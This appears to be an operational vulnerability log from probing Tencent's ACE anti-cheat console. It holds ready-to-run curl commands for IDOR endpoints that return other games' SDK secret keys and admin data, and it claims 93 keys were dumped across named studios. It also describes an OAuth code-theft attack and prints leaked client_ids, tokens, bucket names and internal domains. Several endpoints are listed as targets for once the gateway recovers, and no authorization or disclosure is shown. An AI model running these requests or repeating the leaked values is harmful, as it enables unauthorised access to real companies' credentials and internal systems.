# ACE Console — Vulnerability Database

Target: `intl.anticheatexpert.com` (Tencent ACE Anti-Cheat Expert)
Date: September 1–2, 2026

## CRITICAL

### ACE-001: IDOR — API Secret Keys

| Field | Value |
|-------|-------|
| Severity | **CRITICAL** |
| Endpoint | `POST /cgi/game_info` |
| Auth required | Yes (any registered account, even unactivated) |
| Status | **Confirmed** (93 keys dumped) |

**Reproduction:**
```bash
curl -sk -X POST https://intl.anticheatexpert.com/cgi/game_info \
  -H "Content-Type: application/json" \
  -H "Cookie: ibox_auth_user_token=<token>; ibox_auth_user_id=<email>" \
  -d '{"game_id":"24011","page_type":"18"}'
```

**Response:** Returns `secret_key`, `secret_id` for the specified game — regardless of whether the caller owns that game.

**Impact:** `AnoSDKInit()` uses these keys. Attacker can impersonate any game's anti-cheat SDK client. 93 keys dumped from scanning game_ids 24000–24375 + 6095000–6095085. Affected clients include EA, Mihoyo/HoYoverse, Hypergryph (Arknights), Scopely, Ubisoft, Nexon, Netmarble, Cygames, NCsoft, Bilibili, Pocketpair (Palworld), Com2us.

---

### ACE-002: IDOR — Admin Data / Service List

| Field | Value |
|-------|-------|
| Severity | **CRITICAL** |
| Endpoint | `POST /cgi/game_info` |
| Auth required | Yes (any registered account) |
| Status | **Confirmed** (450+ games) |

**Reproduction:**
```bash
curl -sk -X POST https://intl.anticheatexpert.com/cgi/game_info \
  -H "Content-Type: application/json" \
  -H "Cookie: ibox_auth_user_token=<token>; ibox_auth_user_id=<email>" \
  -d '{"game_id":"24011","page_type":"21"}'
```

**Response:** Admin email, buyer names (e.g. `v_xheliang`, `v_lmjielong`), full service list with purchase dates and deadlines (some to 2050), all service statuses.

**Impact:** Internal org structure, client relationships, contract details exposed. 254 unique emails, 28 `@tencent.com` internal addresses.

---

### ACE-003: OAuth Code Theft via callback-dev.html

| Field | Value |
|-------|-------|
| Severity | **CRITICAL** |
| Endpoint | `assets.code.tencent.com/common/oauth/callback-dev.html` |
| Auth required | No |
| Status | **Confirmed** (code analysis), exploitation requires Tencent internal network |

**Vulnerability:** Dev OAuth callback does `window.opener.postMessage({code}, '*')` — sends OAuth authorization code to ANY opener origin. Production callback validates `state` against `allowed-origin.json` allowlist; dev version skips all validation.

**Leaked credentials:**
- Prod client_id: `d15f1aada3db4be2be622afed0019a29`
- Test client_id: `3c457707400c4e6c98f019536c9ad2d7`
- Server: `git.woa.com` (Tencent internal GitLab)

**Attack scenario:** Attacker hosts a page that opens popup to `git.woa.com/oauth/authorize?client_id=d15f1aada3db4be2be622afed0019a29&redirect_uri=https://assets.code.tencent.com/common/oauth/callback-dev.html`. If a Tencent employee on internal network visits → popup redirects to callback-dev → postMessage sends OAuth code to attacker → full Gongfeng git account takeover.

**Limitation:** Requires victim on Tencent internal network (git.woa.com unreachable externally).

---

## HIGH

### ACE-004: 21 ibox Services Without Auth on CGI

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| Endpoint | `POST /ibox_{ID}/cgi/` (21 services) |
| Auth required | **No** |
| Status | **Blocked** (gateway crash, nginx/1.27.0 → all 500) |

Backend processes requests without auth checks (returns 500 from parsing failure, not 401 from auth). Same bug class as the original `puv_record` no-auth bug.

**Services:** 1973, 2009, 2011, 2051, 2094, 2140, 2145, 2151, 2217, 2218, 2262, 2309, 2358, 2378, 2412, 2530, 2555, 2574, 2593, 2643, 2647, 2732, 2796, 2913

**Key targets when gateway recovers:**
- `ibox_2913/cgi/base/staff_info` — staff names
- `ibox_2913/cgi/feature_deployment` — CDN deploy configs
- `ibox_2913/cgi/feature_force_deploy` — push rules to ALL games
- `ibox_2094/cgi/ace_sdk/download/default` — SDK download
- `ibox_2136/cgi/auth/api/rate_limit/rule/query` — rate limit rules

---

### ACE-005: COS Bucket Name Leaked

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| Endpoint | ibox_2009 JS bundle |
| Status | **Confirmed** (geo-restricted to China) |

Bucket: `iegss-ugc-accessvr-1258344700.cos.ap-guangzhou.myqcloud.com`
Contains: `system_download/ace_auth_demo.zip`, UGC HTTP integration package.
Also found: WAF config bucket `domain-config-1256704386`, SDK path appid `1786004140`.

---

### ACE-006: Documentation Without Auth

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| Status | **Confirmed** |

```bash
curl -sk https://intl.anticheatexpert.com/docs/ACE-files/ugc_access/ace_scene_register_guide.pdf -o guide.pdf  # 1.14MB
curl -sk https://intl.anticheatexpert.com/docs/ACE-files/ugc_access/content_api_test.xlsx -o test.xlsx          # 12KB
```

7 additional doc-center pages accessible via `/doc-center/{sha1_hash}` (Vue SSR, 17KB each).

---

### ACE-007: Test Environment Exposed

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| Host | `test.intl.anticheatexpert.com` |
| Status | **Confirmed** |

`/cgi/doc` processes requests without auth (returns 400 "para unlegal", not 401). `puv_record` already fixed on test (401). Build: `cloud_100260_test/2608201250`.

---

### ACE-008: OAuth Config & Internal Domains Leaked

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| Source | JS bundles + `allowed-origin.json` |
| Status | **Confirmed** |

QQ appId `101531192`, Gongfeng client_id `d15f1aada3db4be2be622afed0019a29`. 10 internal Tencent domains in OAuth allowlist: `lego2b.woa.com`, `devops.woa.com`, `zhiyan.woa.com`, `codecraft.weixin.woa.com`, etc.

---

### ACE-009: CodeBuddy AI Copilot (Internal) Exposed

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| URL | `assets.aicode.tencent.com/gongfeng-copilot-monaco/latest/index.js` |
| Status | **Confirmed** (3.5MB JS, v2.16.1) |

Telemetry: `attaid=00400014144`, `token=6478159937` (verified live on `h.trace.qq.com` — 200). 12 internal `*.woa.com` domains. CI/CD BK-CI config in `external-context.json`.

---

### ACE-010: CDN Files Without Auth

| Field | Value |
|-------|-------|
| Severity | **HIGH** |
| Host | `dl.listdl.com` |
| Status | **Confirmed** (456 files) |

URL pattern: `https://dl.listdl.com/iedsafe/Client/{platform}/{channel}/{hash_A}/{filename}`

456 unique files across iOS/Android/Windows. Anti-cheat rules, VM images, configs. No token, no rate limit. 36 iOS channels, 7 Windows channels.

---

## MEDIUM

| ID | Title | Endpoint | Status |
|----|-------|----------|--------|
| ACE-011 | No-auth game_id enumeration | `POST /ibox_2592/cgi/puv_record` | Confirmed (484 IDs), now 500 |
| ACE-012 | Host header validation missing | Any path with wrong Host | Confirmed (cache poisoning vector) |
| ACE-013 | Rate limit CRUD endpoints | `ibox_2136/cgi/auth/api/rate_limit/rule/*` | Blocked (gateway 500) |
| ACE-014 | SSRF endpoint | `ibox_{2084,2279,2913}/cgi/api/lower_code_interface_call` | Blocked (gateway 500) |
| ACE-015 | Stale auth service | `login.auth.sgp.anticheatexpert.com` | Confirmed (Jul 2025 build, nginx/1.10.3) |
| ACE-016 | Expired TLS cert | `*.oa.com` (app.ibox.oa.com) | Confirmed (expired Aug 17, 2026) |
| ACE-017 | Missing security headers | Main site | Confirmed (no HSTS, CSP, X-Frame-Options) |
| ACE-018 | API docs behind auth | `/api-docs` | Confirmed (401 not 404) |
| ACE-019 | WebSocket endpoints | `/api/ws`, `/cgi/ws` | Confirmed (401, exist but gated) |
